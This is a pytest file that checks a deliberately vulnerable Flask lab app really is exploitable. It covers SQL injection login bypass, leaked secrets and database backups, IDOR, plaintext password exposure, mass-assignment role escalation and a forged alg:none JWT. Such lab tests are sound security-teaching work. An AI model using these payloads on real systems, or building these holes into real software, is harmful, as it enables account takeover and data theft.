"""
tests/test_vulnerable_app.py
─────────────────────────────────────────────────────────────────────────────
Tests that VERIFY vulnerabilities are present and exploitable.
These pass when the app is intentionally broken.

Run: pytest tests/test_vulnerable_app.py -v
─────────────────────────────────────────────────────────────────────────────
"""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))

import pytest
import json


# ── Fixtures ──────────────────────────────────────────────────────────────

@pytest.fixture(scope='module')
def client():
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        'vulnerable_app',
        os.path.join(os.path.dirname(os.path.dirname(__file__)), 'vulnerable_app.py')
    )
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    mod.init_db()
    mod.app.config['TESTING'] = True
    with mod.app.test_client() as c:
        yield c


@pytest.fixture(scope='module')
def admin_client(client):
    """Client with admin session pre-loaded."""
    with client.session_transaction() as s:
        s['user_id'] = 1
        s['user']    = {'id': 1, 'username': 'admin', 'role': 'admin',
                         'password': 'admin123'}
    return client


# ── Route availability ─────────────────────────────────────────────────────

class TestRoutes:
    ROUTES = [
        '/', '/login', '/search', '/comment',
        '/debug', '/config', '/jwt-login',
        '/upload', '/ssrf', '/crypto', '/xxe',
        '/cmd-injection', '/api-lab',
    ]

    @pytest.mark.parametrize("route", ROUTES)
    def test_route_returns_200(self, client, route):
        resp = client.get(route)
        assert resp.status_code == 200, f"{route} returned {resp.status_code}"


# ── SQL Injection ──────────────────────────────────────────────────────────

class TestSQLInjection:
    def test_login_bypass_with_sqli(self, client):
        """' OR '1'='1' -- should authenticate without valid credentials."""
        resp = client.post('/login', data={
            'username': "' OR '1'='1' --",
            'password': 'anything'
        }, follow_redirects=True)
        # Should redirect to dashboard (302→200) not show login error
        assert resp.status_code == 200
        assert b'Invalid credentials' not in resp.data

    def test_search_reflects_db_error(self, client):
        """Malformed input should leak DB error message."""
        resp = client.get("/search?q='")
        assert resp.status_code == 200
        # Error is leaked in response (a deliberate vulnerability)
        assert b'error' in resp.data.lower() or b'syntax' in resp.data.lower() \
               or b'unterminated' in resp.data.lower() or b'Error' in resp.data


# ── Misconfiguration ──────────────────────────────────────────────────────

class TestMisconfiguration:
    def test_config_endpoint_leaks_secret_key(self, client):
        resp = client.get('/config')
        assert resp.status_code == 200
        data = resp.get_json()
        assert data is not None
        assert 'SECRET_KEY' in data
        # Weak hardcoded secret
        assert data['SECRET_KEY'] == 'secret123'

    def test_backup_endpoint_serves_db(self, client):
        resp = client.get('/backup')
        assert resp.status_code == 200
        # SQLite magic bytes
        assert resp.data[:6] == b'SQLite' or len(resp.data) > 100

    def test_debug_endpoint_exposes_internals(self, client):
        resp = client.get('/debug')
        assert resp.status_code == 200
        assert b'session' in resp.data.lower() or b'route' in resp.data.lower()


# ── IDOR ──────────────────────────────────────────────────────────────────

class TestIDOR:
    def test_any_user_reads_any_note(self, client):
        """Unauthenticated access to a private note should succeed (IDOR)."""
        resp = client.get('/note/1')
        # Should return the note — no ownership check
        assert resp.status_code == 200

    def test_user_endpoint_exposes_password(self, client):
        resp = client.get('/user/1')
        assert resp.status_code == 200
        # Plain text password exposed
        assert b'admin123' in resp.data or b'password' in resp.data.lower()


# ── API (No Auth / Mass Assignment) ───────────────────────────────────────

class TestAPI:
    def test_api_users_no_auth_required(self, client):
        resp = client.get('/api/v1/users')
        assert resp.status_code == 200
        users = resp.get_json()
        assert isinstance(users, list)
        assert len(users) > 0

    def test_api_exposes_plain_text_passwords(self, client):
        resp  = client.get('/api/v1/users')
        users = resp.get_json()
        passwords = [u.get('password', '') for u in users]
        # Plain text passwords should be readable (admin123, password1, etc.)
        assert any(p in ['admin123', 'password1', 'bob123', 'letmein']
                   for p in passwords)

    def test_mass_assignment_allows_role_escalation(self, client):
        resp = client.post(
            '/api/v1/register',
            data=json.dumps({'username': 'evil_user', 'password': 'pw',
                              'email': 'evil@test.com', 'role': 'admin'}),
            content_type='application/json'
        )
        assert resp.status_code == 200
        data = resp.get_json()
        assert data.get('user', {}).get('role') == 'admin'


# ── JWT ───────────────────────────────────────────────────────────────────

class TestJWT:
    def test_jwt_login_page_loads(self, client):
        resp = client.get('/jwt-login')
        assert resp.status_code == 200

    def test_alg_none_accepted(self, client):
        """Forge a JWT with alg:none — should be accepted by /jwt-admin."""
        import base64, json as _json
        def b64e(d):
            return base64.urlsafe_b64encode(
                _json.dumps(d).encode()
            ).rstrip(b'=').decode()
        header  = b64e({"alg": "none", "typ": "JWT"})
        payload = b64e({"user": "admin", "role": "admin", "id": 1})
        token   = f"{header}.{payload}."
        resp    = client.get(f'/jwt-admin?token={token}')
        # Should grant admin access (vulnerability confirmed)
        assert resp.status_code in [200, 302]
        assert b'Access denied' not in resp.data


# ── Weak Crypto ───────────────────────────────────────────────────────────

class TestWeakCrypto:
    def test_md5_available(self, client):
        resp = client.post('/crypto', data={'text': 'password', 'algo': 'md5'})
        assert resp.status_code == 200
        # MD5 of 'password' is well-known
        assert b'5f4dcc3b5aa765d61d8327deb882cf99' in resp.data

    def test_plain_text_passwords_shown(self, client):
        resp = client.get('/crypto')
        assert resp.status_code == 200
        assert b'admin123' in resp.data or b'password1' in resp.data
